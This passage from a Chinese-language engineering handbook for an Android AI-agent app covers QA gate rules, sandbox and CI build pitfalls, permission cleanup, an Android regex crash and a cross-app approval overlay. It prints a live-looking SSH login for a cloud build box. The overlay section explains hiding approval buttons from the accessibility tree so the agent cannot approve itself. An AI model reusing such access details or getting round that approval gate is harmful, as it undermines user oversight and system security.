| `harness-baseline.txt` 只增不减（当前 **149**） | 数字变小说明有大面积 SKIP 被当成通过 | `gate.sh` 门禁 5/6 |
| 守卫裁决**不许加 Allow** | 只能拦不能放行，是这套设计唯一的安全性质 | `run-agent-seams-verification.sh` |
| 新 harness 必须「静态断言 + 自编译真跑」两段 | 只 grep 不断言行为 = 假绿 | `gate.sh` |
| 断言要数真实判据，不许为凑数写恒真断言 | `assertion-census` 会统计 | `scripts/qa/lib/` |
| 参考开源项目**只读思路，不抄代码** | 用户明确要求 | 人工评审 |

改完代码如果某个文件行数超了冻结值，**不要直接调大基线**——先问自己能不能不涨。
真必须涨，在 `arch-baseline.txt` 里写清「哪一天、因为什么、涨了多少」。

---

## 5. 环境与工具链（踩过的坑）

### 5.0 人工做变异后必须重新编译，否则 harness 读到旧 class（2026-12-09 踩）

症状：手工把 `Rehearsal.kt` 改坏跑了一遍单测（确认能红），还原源码后单跑 harness
却仍然红，而且红的正是刚变异的那几条。

根因：harness 的 classpath 指向 `build/` 里的 Gradle 产物；手工跑单测时编译进去的是
**变异版**，还原源码后没有重新 `:core:compileDebugKotlin`，产物还是坏的。
`mutation-gate.py` 自己用 `kotlinc` 编到临时目录，所以它不受影响——差别就在这。

规矩：**手工变异验证完，先 `./gradlew :core:compileDebugKotlin`（或跑一次单测），
再跑 harness。** 否则会花十分钟去查一个不存在的逻辑错误。

### 5.1 没有 Android SDK

本机**不能** `./gradlew assembleDebug`。验证靠两条腿：

- **CI**（GitHub Actions）做真编译；
- **本地**靠 `scripts/qa/` 里的 harness 用 `kotlinc` 自编译被测的纯 Kotlin 文件（不碰 Android 类型）。

这也是为什么新逻辑要尽量放在「零 Android 依赖」的文件里——**能自编译，才能在沙箱里真跑**。

### 5.2 坑一：CA 证书文件整个不存在

症状：`git clone/push` 报 `Failed to connect ... port 443`，`curl https://api.github.com` 返回 `000`，
但 `getent hosts` 正常、`/dev/tcp` 能建连。

根因：`/etc/ssl/certs/ca-certificates.crt` 不存在（不是过期），TLS 握手直接失败。

```bash
mkdir -p /etc/ssl/certs
cp "$(python3 -c 'import certifi;print(certifi.where())')" /etc/ssl/certs/ca-certificates.crt
```

### 5.3 坑二：自建 kotlinc 缺 `-kotlin-home`

症状：harness 的「自编译」段红成 `cannot access built-in declaration 'kotlin.Int'.
Ensure that you have a dependency on the Kotlin standard library`——看起来像代码坏了，
其实是编译器找不到自己的 stdlib。

根因：K2JVMCompiler 靠 `-kotlin-home` 定位 `lib/kotlin-stdlib.jar`；不给它，它会从
`java.class.path` 反推，推不出来，于是**只要显式传了 `-cp` 就丢 stdlib**。

修法（自建 wrapper 的 `exec` 行）：

```sh
exec java -cp "$CP" "$MAIN" -kotlin-home "$BASE" "$@"
```

配套：`$BASE/lib/` 下还要有 `kotlin-compiler.jar` 的运行期依赖（trove4j、annotations），
以及各 runner 按固定文件名找的 `kotlinx-serialization-json-jvm.jar`、
`kotlinx-serialization-core-jvm.jar`、`kotlinx-serialization-compiler-plugin.jar`。
缺插件的症状是 `plugin classpath entry points to a non-existent location: `（冒号后为空）——
看起来像语法错误，其实是 `-Xplugin=""`。

### 5.4 坑三：手工建 `v0.XX` release 会抢走 Latest 徽章（2026-11-22）

症状：README 写「产物在 tag `latest`」，点进去却是 11 天前的 `AgentKit-1.674-debug.apk`。

根因：GitHub 的 **Latest** 徽章按 release 的 `created_at` 挑非 prerelease、非 draft 的那一个，
**不看资产后来有没有被覆盖**。`latest` 这个 release 建于 2026-10-11（建仓当天），
CI 每天往里覆盖 `app-release.apk`；v0.27–v0.34 建于 10-14 之后，于是徽章落在 v0.34。

修法（已做）：把 v0.27–v0.34 共 8 个 release 标成 prerelease，徽章回到 `latest`。
`gh release edit` **不支持按 tag**，要按 release id：

```bash
gh api repos/$REPO/releases --jq '.[] | "\(.id) \(.tag_name)"'   # 取 id
gh api -X PATCH repos/$REPO/releases/<id> -F prerelease=true
gh api repos/$REPO/releases/latest --jq '.tag_name'               # 应输出 latest
```

**不要再手工建 `v0.XX` release**——它会把徽章抢走，而且不会自己回来。
标 prerelease 不删包，老下载链接仍然可用。

**正式发版走 workflow 的 `formal_tag` 输入，别在网页上点**（2026-11-26 起）。
`Build Release APK` 用 `workflow_dispatch` 触发时多了一个 `formal_tag` 字段：
填 `v1.894` 就在 latest 之外多建一个长期 Release，留空则只滚动更新 latest。

```bash
gh workflow run build.yml --ref main -f formal_tag=v1.894
```

这条路径的三点设计，都是为了不再重演上面那个坑：

1. `gh release create --latest=false`——release 仍是 Full release（不像 v0.27–v0.34
   那样挂 Pre-release 标签），但显式不抢 Latest 徽章；
2. 发完自查徽章，万一跑偏就把 `latest` 自己的 `make_latest` 标回 true（只改这一个
   字段，不碰刚发的正式版）；仍修不回来就**红掉这一步**，不静默放过；
3. 禁止网页手建的另一半原因是可复现：`formal_tag` 只有走 CI 才能保证「tag 打在哪条
   commit、资产是不是这一轮的包、QA gate 过没过」三者对齐。手工建的时候，tag 默认
   打在默认分支 HEAD，资产靠上传，发出去之后无法证明它对应哪次构建。

要弄清受影响的是谁：`UpdateChecker` 写死 `releases/tags/latest`，按 **tag 名**直取，
不读徽章。所以徽章被抢**不会**让 App 的自更新失效——它毁的是「发给别人的那个链接」
（`releases/latest/download/...`，以及按这个形式配置的镜像）。这两件事历史上被混为
一谈，实际是两条独立的链路。

还有一处容易配错：**插件必须与编译器同一种打包**。`kotlin-compiler.jar`（非 embeddable）
配非 embeddable 的插件；`kotlin-compiler-embeddable.jar` 配 embeddable 插件。混用会得到
`NoSuchMethodError: KtClassLikeInfo.getScopeAnchor()`，栈里全在序列化插件内部，与业务无关。
最省事的做法是**缓存与 `$KC_HOME` 全部用 embeddable**——那样两处解析到的是同一个 jar，
不存在混配的可能。

### 5.4 坑三：`/usr/bin/awk` 是断链

症状：`r03` / `title-owner` / `runall` 在同一轮里一起红，日志写「ChatScreen 结构变了，
断言失效」「找不到 maybeGenerateTitle 函数体」——看起来像代码被改坏了。

根因：`/usr/bin/awk -> /etc/alternatives/awk`，而目标不存在（`mawk` 装了但 alternatives
没建链）。这些断言用 `awk '/pattern/,/^}/'` 截取代码块，awk 一失败就截出空串。

修法：`ln -sf /usr/bin/mawk /usr/bin/awk`。

### 5.5 推送

- 直连 `github.com:443` 时通时断，**单次 200 不代表大对象能传完**。判据要看三层（解析 / 单请求 / 实际传输），
  细节见 [`docs/ops/沙箱网络与GitHub通道说明.md`](docs/ops/沙箱网络与GitHub通道说明.md)。
- 写权限需要 PAT，**沙箱里不保存凭据**。`git push` 走不通时，可用 GitHub Git Data API 逐个 blob/tree/commit 上传，
  但同样需要 token。
- 注意：用 API 重建提交会让 SHA 变化。**判断「有没有传上去」要比对树对象**
  （`git rev-parse HEAD^{tree}` vs `origin/main^{tree}`），不要看 SHA。

### 5.5.1 坑五：Maven Central 429（2026-11-20 连踩两次）

症状：CI 的 `build` job 红在 **`Unit tests (core: ...)`** 这一步，但日志里没有任何测试失败——
反而是 `Could not resolve org.jetbrains.kotlin:kotlin-reflect:1.9.23 ... 429 Too Many Requests`，
23 秒就 BUILD FAILED。

根因：短时间连推/连 rerun 时，runner 要从 Maven Central 重新解析 gradle 插件 classpath，
被限流。**步骤名会把人骗去查测试**，实际是环境。

判据：日志里搜 `429` 或 `Could not resolve`；若是，等几分钟 rerun，不要改代码。
缓解：一轮把改动攒够再推（这轮 1 小时内推了 4 次，撞了两次）。

**第三次（2026-11-20 下午，第九批）换了个战场**：这回红的是 `mutation-gate` 的
「Kotlin 编译器与运行时库」，`Process completed with exit code 22`，**日志一个字都没有**。
exit 22 是 `curl -f` 拿到 4xx/5xx 时的退出码；`-f` 会把响应体丢掉，`-S` 只对连接错误生效，
所以既看不到 429 也看不到 404。当时只能重跑——重跑即绿，确认是 Maven 限流。

已改（`build.yml` 的 `fetch()`）：失败时打印 `URL（HTTP xxx）`。本地用真 404 验证过输出。
下一代再遇到这条红，先看那行 URL 与码：**429/502 重跑，404 是版本号或路径写错**。

> 教训与 5.5.1 开头那句一脉相承：失败步骤名会骗人，**退出码也会**。
> `exit 22` 看起来像「测试失败」，实际是下载失败；而下载失败的日志被 `-f` 清过场。

### 5.5.2 已定位（2026-11-20）：`ConversationShardRecoveryTest.主索引丢失时按分片重建全部会话`

现象：`core:testDebugUnitTest` 偶发 `AssertionError at ConversationShardRecoveryTest.kt:126`
（4 tests / 1 failed），rerun 即过。共四次：2026-11-19 23:36、11-20 05:10、05:18、08:49。

**不是分片恢复的 bug，是第 126 行那条「删索引备份」的断言太脆。** 具体：

```kotlin
assertTrue("删索引备份", File(root, indexFile().name + AtomicJsonFile.BACKUP_SUFFIX).delete())
```

`.bak` 只在「主文件已存在时的**再一次**写」才产生（见 `AtomicJsonFile.writeLocked`：先
`copyTo(bak)` 再 rename）。而 `ConversationStore.schedulePersist` 有 400ms 去抖，seed 期间的
四次改动（两次 create + 两次 append）大多合并成一次写——**一次写不会留 .bak**。
写几次取决于 flush 与去抖计时器的相对时序，慢机器上反而更容易写两次。

用真实 store 循环 200 次量了一遍：**192 次有 .bak，8 次没有（4%）**。这就是「本地 300 轮
不复现、CI 四次红」的全部解释——不是概率低到看不见，是之前没有用对的复现姿势
（旧复现程序没打在「.bak 存不存在」这个变量上）。

修法：断言的对象从「删除动作的返回值」改成「删完之后 .bak 不存在」。用例要的是
「两份都不可用」（否则 recover 会走 `.bak` 而不是分片扫描），不是「备份一定存在」。
「有 .bak 但内容坏」由 `corruptIndexAndBackup` 那条用例覆盖，两条合起来才是完整分支覆盖。

### 5.5.3 待观察（2026-11-23）：`run-t01-probe2.sh` 的 300ms 取消窗口

现象：`scripts/qa/run-t01-probe2.sh` 红了一条——
`streamChat：增量先达 → 取消窗口有界（读返回前不上抛）→ …`（`T01AdversarialProbe2.kt:334`），
同一 commit 重跑即过。该次只改了 `scopedRegistry` → `ToolScope.viewOf`，与 `OpenAIClient`
的 channelFlow 无关；mutation-gate job 当时是 success（111 条全捕获）。

可疑点是它自带的一条**时序断言**，而不是缺陷：

```kotlin
job.cancel()
delay(300)
assertTrue("cancel window: not surfaced while read blocked", thrown == null)
```

这条断言语义上要求「300ms 后 producer 仍阻塞在 gate 上」。它成立与否取决于
`delay(300)` 与「取消传播到 producer」的先后——CI 负载高、GC 停顿、调度抖动时，
producer 有可能在这 300ms 内就退出了，`thrown` 便不再是 null。断言方向是**反的**
（把「还没发生」当成必须成立），所以任何加速都会让它红。

目前只遇到一次，暂不改。**下次再红先看是不是这条**，若是，修法是把它从
「必须为 null」改成「null 或已是 CancellationException」的二选一——那才是这条用例
真正想守的东西（不悬挂、不吞取消），而不是「必须在 300ms 前保持沉默」。

### 5.6 坑四：沙箱清理后 45 个 runner 集体 SKIP

症状：`run-all.sh` 汇总变成 `PASS=97 SKIP=45`（当时基线是 `PASS=104 SKIP=38`；
现在是 147/0），
一个 FAIL 都没有。看起来「环境干净、一切正常」，实际是**编译型验证整体消失**——
比报红更危险，因为门禁照样绿。

根因：这些 runner 的 `[B] 行为` 段要真编真跑，靠 `scripts/qa/lib/deps.sh` 从
`$QA_GRADLE_CACHE`（默认 `~/.gradle/caches/modules-2/files-2.1`）里找
`kotlin-compiler-embeddable` / `kotlin-stdlib` / `kotlinx-coroutines-core-jvm`。
沙箱重建后这个缓存是空的，`COROUTINES` 解析为空串 → 脚本 `exit 3` 自述 SKIP。
注意 `KOTLINC/STDLIB` 有 `$KC_HOME/lib` 回落，**`COROUTINES` 没有**，所以光设
`KC_HOME=/tmp/kotlinc` 不解决问题。

修法：造一个 maven 布局的假缓存，把 `/tmp/kotlinc/lib` 的 jar 拷进去：

```bash
C=/tmp/qacache
for p in org.jetbrains.kotlin/kotlin-compiler-embeddable:kotlin-compiler-embeddable-1.9.25 \
         org.jetbrains.kotlin/kotlin-stdlib:kotlin-stdlib-1.9.25 \
         org.jetbrains.kotlinx/kotlinx-coroutines-core-jvm:kotlinx-coroutines-core-jvm-1.8.1 \
         org.jetbrains.intellij.deps/trove4j:trove4j-1.0.20200330 \
         org.jetbrains/annotations:annotations-13.0 ; do
  d=${p%%:*}; f=${p##*:}
  mkdir -p "$C/$d"; cp -L "/tmp/kotlinc/lib/${f%%-[0-9]*}.jar" "$C/$d/$f" 2>/dev/null || true
done
# 然后：AGENTKIT_GRADLE_CACHE=/tmp/qacache bash scripts/qa/run-all.sh
```

**必须用 `cp`，不能用 `ln -s`**：`deps.sh` 里是 `find "$dir" -type f`，软链不是 `-type f`，
会被悄悄跳过——症状与「没建缓存」一模一样，白折腾一轮。（这一条是实测踩出来的。）

判据：`PASS` 回到 104 左右，且 `run-voice-arbiter-verification.sh` 的 `[B]` 段
能打出 `B1…B22` 那 22 条，而不是一行 `KS_HARNESS_SKIP`。

### 5.7 坑五：Gradle 缓存里的畸形 `h/` 目录让 84 个 runner 一起红

症状：全量汇总 `PASS=53 SKIP=1 FAIL=94`，日志里一片
`BackendException` / `NoClassDefFoundError: kotlin/reflect/jvm/ReflectJvmMapping`，
或 `module was compiled with an incompatible version of Kotlin (2.2.0, expected 1.9.0)`。

根因：`~/.gradle/caches/modules-2/files-2.1/org.jetbrains.kotlin/kotlin-compiler-embeddable/h/`
里躺着一个 2.2.21 的 jar——**版本目录名是 `h`，不是版本号**。老 harness 用
`find … | head -1` 取编译器，路径更浅的 `h/` 排在 `1.9.25/<hash>/` 前面，于是拿到的
编译器是 2.2.21、stdlib 是 1.9.23，两边对不上。

同一个坑在 `kotlin-stdlib` / `kotlinx-coroutines-core-jvm` /
`kotlinx-serialization-json-jvm` / `kotlinx-serialization-core-jvm` 各有一份。

```bash
# 先看有没有
find ~/.gradle/caches/modules-2/files-2.1 -maxdepth 3 -type d -name h
# 有就挪走（别直接删，先确认里面只有那一个 jar）
```

为什么 `deps.sh` 的 harness 不受影响：`qa_find_jar` 按 `qa_kotlin_version` 取**同版本**，
不走裸 `head -1`。约 19 个老脚本仍是裸 find——干净缓存里没事，缓存一脏就集体红。

### 5.8 坑六：沙箱重建后 `/tmp/kotlinc` 没了，7 个老 harness 报「插件路径不存在」

CI 里有一段 shim（`.github/workflows/build.yml` 的「Prepare kotlinc shim」）会在
`/tmp/kotlinc` 造一个同名 `kotlinc`，并把序列化编译器插件放到
`lib/kotlinx-serialization-compiler-plugin.jar`。沙箱不跑 CI，这段就没人做。

症状：`error: plugin classpath entry points to a non-existent location:
/tmp/kotlinc/lib/kotlinx-serialization-compiler-plugin.jar`。

修法：照 CI 那段复刻一遍即可（`KJAR/STD/TROVE/ANN` 都从缓存取，
插件从 maven central 下 `kotlin-serialization-compiler-plugin-embeddable-1.9.25.jar`）。
**插件必须与编译器同为 embeddable 变体**——非 embeddable 插件配 embeddable 编译器
会在编译期内部崩溃（exit=2）。

### 5.9 云端构建机（instabox）：沙箱编不了的，这里能编

沙箱没有 Android SDK，`app` 侧只能靠 CI。2026-11-20 起多了一条通道：

```
ssh -p 2222 ibssh_viqb5x6t7oyvhjlovwzqltapii@ssh.instabox.sh
```

Debian 13 / 4 核 / 7G 内存 / JDK 21 / 持久卷 `/data/home`。**SDK 已装好**
（`~/android-sdk`：platform-34、build-tools 34.0.0、emulator、API 30 x86_64 镜像），
仓库在 `~/work/Polaris`。

一次完整验证（实测耗时）：

| 步骤 | 命令 | 耗时 |
|---|---|---|
| 拉第三方源码 | `bash scripts/fetch-llama.sh git` | ~40s（有网，commit 校验通过） |
| Kotlin 编译 | `./gradlew :app:compileDebugKotlin` | 47s |
| core 单测 | `./gradlew :core:testDebugUnitTest` | 19s（**224 条**） |
| app 单测 | `./gradlew :app:testDebugUnitTest -PnoNative=true` | 14s（**18 条**） |
| 出 APK | `./gradlew :app:assembleDebug -PnoNative=true` | 25s（28MB） |
| 静态检查 | `./gradlew :app:lintDebug` | 48–64s |

四点要注意：

1. **必须 `-PnoNative=true`**（或先跑 `fetch-llama.sh`）。仓库不带 `llama.cpp`，
   主 CMakeLists 第一件事就是 `add_subdirectory` 它，缺了直接 FATAL。
2. **模拟器只能软件模拟**：容器里 `/dev/kvm` 是个假节点（`ioctl KVM_GET_API_VERSION`
   报 `ENODEV`），加 `-accel off` 才起得来。代价是启动 3–5 分钟、`MainActivity`
   冷启 21s、SystemUI 会自己 ANR 一次（**不是 app 的问题**）。
3. **模拟器要 >7.2G 空闲**（`Not enough space to create userdata partition`），
   而 AVD 的 `disk.dataPartition.size` 改小**没用**——那是固定门槛。腾空间最省事的是
   删 `~/android-sdk/ndk`（2.1G，`-PnoNative` 构建用不到，要编 arm64 再装回来）。
4. **输入框点不进去**：纯软件模拟下 Compose `BasicTextField` 拿不到焦点
   （`focused=false`、`mInputShown=false`，换成 DOWN/UP 分离事件也一样）。
   点击按钮正常（菜单、抽屉、「先自己看看」都能点中）。所以模拟器能验
   「渲染 + 导航 + 数据落盘」，验不了「打字」。

**别把它当真机**：APK 是 `noNative` 的，本地 llama 推理链路完全没跑；
真机矩阵（P1–P3 容器、语音、桌宠悬浮窗）仍然只有 arm64 真机能验。

还有一招很好用：**在目标 API 上直接验某个符号在不在**。写 6 行 Java，`javac --release 11`
（d8 认不得 major 65，不降级会报 `Unsupported class file major version`）→
`d8 --min-api 26` → `adb push` → `adb shell dalvikvm -cp x.dex Probe`。
验 `BigInteger.TWO` 时输出 `NoSuchFieldException`，比翻文档可信。

### 5.10 坑七：`BigInteger.TWO` 在 minSdk 26 上崩，而所有既有判据都绿

`app/.../automation/adb/Spake2Ed25519.kt` 用了 7 次 `BigInteger.TWO`。它是 **Java 9**
加的静态字段，Android 平台的 `java.math.BigInteger` 到 **API 33** 才有；
`minSdk = 26` 且项目没开 core library desugaring。

后果不是「用到才崩」——它写在 `object Ed25519` 的**顶层 val 初始化式**里（`P` 和 `L`），
也就是**类一被加载就执行**。「进 ADB 无线配对」即 `NoSuchFieldError`，崩在类初始化，
`try/catch` 接不住。

它为什么能活到现在：

| 判据 | 为什么看不见 |
|---|---|
| 编译 | JDK 21 有 `TWO`，过 |
| JVM 单测（`Spake2Verification` 15 条） | 同上，全绿 |
| arch-guard | 只管分层/行数/schema 单点 |
| CI | **CI 不跑 lint** |

2026-11-20 在云端第一次跑 `:app:lintDebug` 才抓出来（13 条 NewApi 里 7 条是它）。

修法：全部改成 `BigInteger.valueOf(2)`（`valueOf` 对 -16..16 有缓存，零额外开销），
并在文件头写清「为什么不许写 TWO」；`arch-guard` 新增 [J] 段，禁
`BigInteger.TWO` / `List.of` / `Set.of` / `Map.of` / `copyOf` 这些 Java 9+ 平台符号
（带反向自检：已知坏样本必须被正则命中）。变异验证：改回 `TWO` → 守卫变红并指出行号。

**教训**：JVM 单测跑在**比目标平台新**的 JDK 上，这类「新平台才有」的符号它天生看不见。
判据要落在**目标平台**（lint 的 API 检查），或者至少落在**符号级 grep** 上。

---

### 5.11 权限：清单 29 条、日常零弹窗，以及两个真死路

用户的原话是「我们的应用好像都没向手机要过权限」。核查后这个观察成立，但它不是缺陷——
是 `targetSdk = 28` + 全走系统选择器的结果。真正的问题是另外两件。

**先看事实**（云端模拟器 API 30，`dumpsys package com.beichen.polaris`）：

| 层 | 内容 | 装完的状态 |
|---|---|---|
| 运行时危险权限 | `RECORD_AUDIO`、`POST_NOTIFICATIONS` | 全 `granted=false`，启动流程一次都不申请 |
| 特殊权限 | 悬浮窗 / 无障碍 / 通知监听 / 使用情况 / 电池优化 / 安装未知应用 / Shizuku | 不弹窗，全是「跳系统设置页」 |
| normal | INTERNET、前台服务系列、QUERY_ALL_PACKAGES 等 | 安装即授予 |

运行时申请点只有 3 处，全部在「用户主动打开某功能」那一刻：开完成提醒要通知
（`SettingsScreen.kt:256`）、开桌面助手要麦克风（`SettingsScreen.kt:480`）、声音克隆点录音
（`VoiceCloneScreen.kt:230`）。

**死路一：聊天页语音永远拿不到授权。** `ChatScreen.startVoiceInput` 只判断
`AsrDirectory.isInstalled()`，装了模型就直接开面板；面板里 `LocalSpeechInput.start`
发现没权限只回报一行红字，没有按钮也没有跳转，而本应用设置页里根本没有「麦克风」这一项。
从聊天页进来的用户被卡死在这里。同一仓库里 `VoiceCloneScreen` 的写法是对的（先 `launch`），
所以这是漏改。修法：闸门前移到入口——模型未装给下载指引，未授权先弹系统框，已问过还被拒
则送应用详情页（`ACTION_APPLICATION_DETAILS_SETTINGS`）。实现落在新文件
`ui/VoiceInputGate.kt`（`rememberVoiceInputGate`），`ChatScreen` 只留一行调用
（3235 → 3194，顺带把 arch-baseline 收紧）；不抽出去的话，ChatScreen 的 1500 行上限
当场就红。

**死路二：11 条声明在代码里零使用。** `CAMERA`、`READ/WRITE_EXTERNAL_STORAGE`、
`READ_MEDIA_IMAGES/VIDEO/AUDIO`、`MANAGE_EXTERNAL_STORAGE`、`WRITE_SETTINGS`、
`SCHEDULE_EXACT_ALARM`、`SET_ALARM`、`KILL_BACKGROUND_PROCESSES`。存储那 6 条尤其没必要：
图片/文件/备份全走 `GetContent` / `OpenDocument` / `PickVisualMedia`，`contentResolver`
拿到的是用户当场授予的单个 uri；`MANAGE_EXTERNAL_STORAGE` 在 targetSdk 28 上被系统直接忽略。
`CAMERA` 更糟——它是危险权限，会在系统「权限」页里摆出一个用不上的「相机」条目。
清单 29 条 → 18 条。

**顺带核实的一件事**：`ProotRunner` 用 `-b /sdcard` 把外存挂进容器，但 App uid 读不到。
模拟器上 `run-as com.beichen.polaris ls /sdcard` → `Permission denied`（uid 10130）。
这条绑定只对 uid 2000 的调试通道（Shizuku / adb shell）有效——`ShellCommandRules` 的注释
本来就是这么写的。删掉存储权限**不改变**这个现状：App 从未申请过它，也从未以自身 uid
读过外存。

判据 `scripts/qa/run-permission-gate-verification.sh`（24 条）：五个入口要素 + 11 条死声明
必须不在 + 9 条保留项不许误删 + 危险权限必须有 `launch` 点 + 反向自检（把旧实现喂进去必须红）。
变异验证：加回 `CAMERA`、替换 `ACTION_APPLICATION_DETAILS_SETTINGS` → 3 条红，恢复后全绿。

**未验证的**：真机上点语音按钮是否真弹系统框（模拟器缺 ASR 原生库，`isInstalled()` 过不去，
入口走到「先下模型」那一支）。这一条留给真机清单。

---

### 5.12 坑八：Android 的正则不是 OpenJDK 的正则（ICU 花括号）

**现象**：2026-11-21 真机（`1.827`）点「快捷指令」，直接闪退。崩溃记录：

```
java.lang.ExceptionInInitializerError
at com.beichen.polaris.core.PromptVariablesKt.extractPromptVariables(Unknown Source:0)
```

**根因**：`core/PromptVariables.kt` 顶层的占位正则

```kotlin
private val PROMPT_VARIABLE = Regex("""\{\{\s*([^{}\n]+?)\s*}}""")
```

结尾那两个 `}` **没转义**。JVM 上完全合法（OpenJDK 的 `Pattern` 把孤立 `}` 当字面量），
所以 `:core:testDebugUnitTest` 全绿。但 Android 的 `java.util.regex.Pattern` 底下是
**ICU4C**，对花括号配对要求严格，直接抛 `PatternSyntaxException: Syntax error near index 23`。

而那行在文件顶层 `val` 的初始化式里 → 异常被包成 `ExceptionInInitializerError` →
**类加载即崩**，`try/catch` 接不住（炸的是 `<clinit>`，不是方法体）。
触发点极窄：只有「提示词模板里带 `{{变量}}`」的路径会碰 `extractPromptVariables`，
所以这个功能从上线起就是死的，而没人点过——真机上第一次点就崩。

**实证**（API 30 模拟器，`javac --release 11` → `d8 --min-api 26` → `dalvikvm` 探针）：

| 正则 | 结果 |
|---|---|
| `\{\{...\s*}}` | **FAIL** `Syntax error near index 23` |
| `\{\{...\s*\}\}` | OK，`find=true g1=name` |
| `a{` | FAIL `Error in {min,max} interval` |
| `a]` | OK（右方括号不严格） |
| `a{2,3}` | OK |
| `x[}]y` | OK（字符类内的花括号安全） |

**为什么四个判据都没看见**：编译过（编译器不管正则语义）、JVM 单测过（引擎不同）、
arch-guard 的 [J] 段只查**符号**不查**语法**、CI 不跑 Android 运行时。
和坑七（`BigInteger.TWO`）是同一个形状：**JVM 能跑、Android 不能**。

**修法**：`...\s*\}\}`，并把理由写在文件头（下一次有人「简化」时能看见）。

**新判据** `scripts/qa/run-regex-compat-verification.sh`（5 条）：

- [A] 提取全仓 `Regex(...)` 字面量，**含 `"""...""" + """..."""` 拼接**（事故点的两条
  secret 正则就是拼接写法，只取第一段会得到假阳性）；
- [B] 按 ICU 规则逐条判定：字符类外 `{` 必须是合法 `{n,m}` 量词开头或已转义，
  `}` 必须与之配对或已转义；
- [C] 反向自检：已知坏样本（`}}`、`a{`、`a}b`）必须红，已知好样本（`\}\}`、`a{2,3}`、
  `x[}]y`、`a]`）必须绿——没有这段，正则写错会让门禁永远绿；
- [D] 回归锁：`PromptVariables.kt` 里那行原文必须还在（防止有人改回去）。

变异：把修复改回 `}}` → B2 + D1 两条红，并指出 `PromptVariables.kt:38`；恢复后 5/5 绿。

**全量体检结论**：仓库里 95 条可静态提取的正则，在 API 30 上**全部编译通过**（0 失败）。
另有 11 条含 `$` 的模板拼接正则无法静态判定（`AgentLogger`、`ToolchainInstaller`、
`LocalToolCallParser`、`TerminalSessionPool`、`MarketModels`、`MemoryAutoCapture`、
`ShellTool`），它们是「运行时才成形」的正则，需要单独审——已记进未决事项。

---

### 5.13 跨应用审批浮层：审批卡必须跟着界面走

**现象**（用户 2026-11-21 真机反馈，原话）：

> 让它去 QQ 发消息，它就会跳到 QQ 那里，但是它点确定了，它还在北辰那里……
> 我又得回到北辰点确定，再跳回去，它又自己跳回去，很麻烦。

拆开是三件事挤在一起：

1. 审批卡是 Compose `Dialog`，只挂在北辰的 `MainActivity` 窗口上。自动化跳到目标
   应用后北辰进后台，`Dialog` 不在屏幕上，而 `awaitApprovalDecision` 的 30 秒倒计时
   照跑——用户还没看到卡，闸门已经落下（`tool.end code=approval_denied`）。
2. 用户切回北辰点「允许」后，进程虽在前台，但 Agent 已经重新读了一遍界面并继续
   跳转，用户看到的界面又变了。一次操作变成两三次应用切换。
3. 「本次会话不再询问」那一行是小字链接，真机上没人看见，于是每一步都回来点一次。
   截图里一次发消息任务有 8 个工具调用，其中 4 个需要审批。

**为什么不能靠「把 Dialog 换个位置」解决**

`Dialog` 的窗口属于 Activity。Activity 在后台就没有窗口可画，这不是布局问题。
跨应用显示只有三条路：通知、`SYSTEM_ALERT_WINDOW` 悬浮窗、无障碍浮层。

**为什么选无障碍浮层**

`TYPE_ACCESSIBILITY_OVERLAY` 是 `AccessibilityService` 专属窗口类型，
**不需要 `SYSTEM_ALERT_WINDOW`**。而要做自动化，无障碍必定已经连上，所以在所有
会触发审批的场景里这条路都成立，不多要一个用户得手动去开的特殊权限。

走 Shizuku / 无线调试（无障碍没开）时浮层不挂载，`overlayReady` 保持 false，
应用内 `Dialog` 照旧渲染——功能不退化，只是少了跨应用那一步。

**三个不能省的窗口细节**

| 细节 | 不加会怎样 |
|---|---|
| `FLAG_NOT_FOCUSABLE` | 抢焦点，把输入法顶掉——而自动化此时可能正在往输入框打字 |
| 不加 `FLAG_NOT_TOUCHABLE` | 加了按钮永远点不动；窗外穿透靠 `FLAG_NOT_TOUCH_MODAL` |
| `IMPORTANT_FOR_ACCESSIBILITY_NO_HIDE_DESCENDANTS` | `ui_tree` 会把「允许本次」读给模型，**模型自己批自己** |

**遮挡会不会导致点错**：不会。浮层只在「有一张卡在等」时出现，那一刻 Agent 正卡在
审批挂起里，不派发任何手势；用户点完卡片立即消失，Agent 才继续。时序上不重叠。

**结构**：`automation/ApprovalBridge.kt`（进程级中转，`pending` / `overlayReady` /
`Sink`）+ `automation/ApprovalOverlay.kt`（原生 View 浮层）+ 服务挂载 + ViewModel 发布。

判定逻辑仍然只有一份：浮层点按钮回调 `ChatViewModel.approveOnce / approveAlways /
denyApproval`，档位与白名单仍在 `ApprovalTier` / `ApprovalScope`。浮层只负责显示。

**判据** `scripts/qa/run-approval-overlay-verification.sh`（15 条）：窗口类型、
三个标志位、无障碍树排除、接线、不双份、失败降级，以及反向自检（喂
`APPLICATION_OVERLAY + NOT_TOUCHABLE` 的坏样本必须判红）。判据读文件时**剔除注释行**
——第一版就踩了这个坑：注释里写着「不能加 FLAG_NOT_TOUCHABLE」，被 grep 当成实现命中。

---

### 5.14 静音幻觉：不开口也会识别出三个字

**现象**（用户 2026-11-21 真机，原话）：

> 我根本就没有说话，试一下它是不是我没说话，它也会乱识别出其他东西

日志里连按四次，得到 3 / 3 / 4 / 0 字：

```
11:55:13 [AsrInput] 离线识别完成：3 字（2605ms）
11:55:39 [AsrInput] 离线识别完成：3 字（1565ms）
11:55:46 [AsrInput] 离线识别完成：4 字（2307ms）
11:55:53 [AsrInput] 离线识别完成：0 字（3010ms）
```

四次的日志**全部是成功**，没有一条 error。用户什么都没说，输入框里却多了一句话。

**这不是「识别不准」，是两件事叠在一起**

1. `OfflineAsrEngine` 收尾时把峰值拉到 0.9（本意是救离手机半米的轻声说话）。
   静音的峰值只有 0.003 上下，`gain = 0.9 / 0.003 = 300`——**底噪被放大成「很响的音频」**。
2. paraformer 对任何非静音输入都会给出一串最可能的汉字，它没有「没人说话」这个输出。

所以只看阈值不够：**判定必须发生在放大之前**。顺序反了，判定看到的是被自己放大的
噪声，阈值再准也没用。这是本轮唯一一个「逻辑对、位置错」的 bug，
`run-asr-silence-verification.sh` 的 [A] 专门比较两个语句的行号。

**为什么不干脆把放大关掉**

轻声说话（0.04 左右）不放大识别会漏字，这在上一条里已经踩过。放大是对的，错的是
「不看有没有人声就放大」。现在两者互锁：先判有人声，再放大。

**阈值的三个常数（都在 `core/voice/SpeechPresence.kt`）**

| 常数 | 值 | 为什么是这个值 |
|---|---|---|
| `FRAME_MS` | 20 | 语音处理的常规粒度；再短会被 VAD 抖动带偏，再长会吃掉短音 |
| `MIN_SPEECH_MS` | 200 | 「嗯」一声约 300ms；200 不会误杀，又能挡掉敲桌子（30–50ms） |
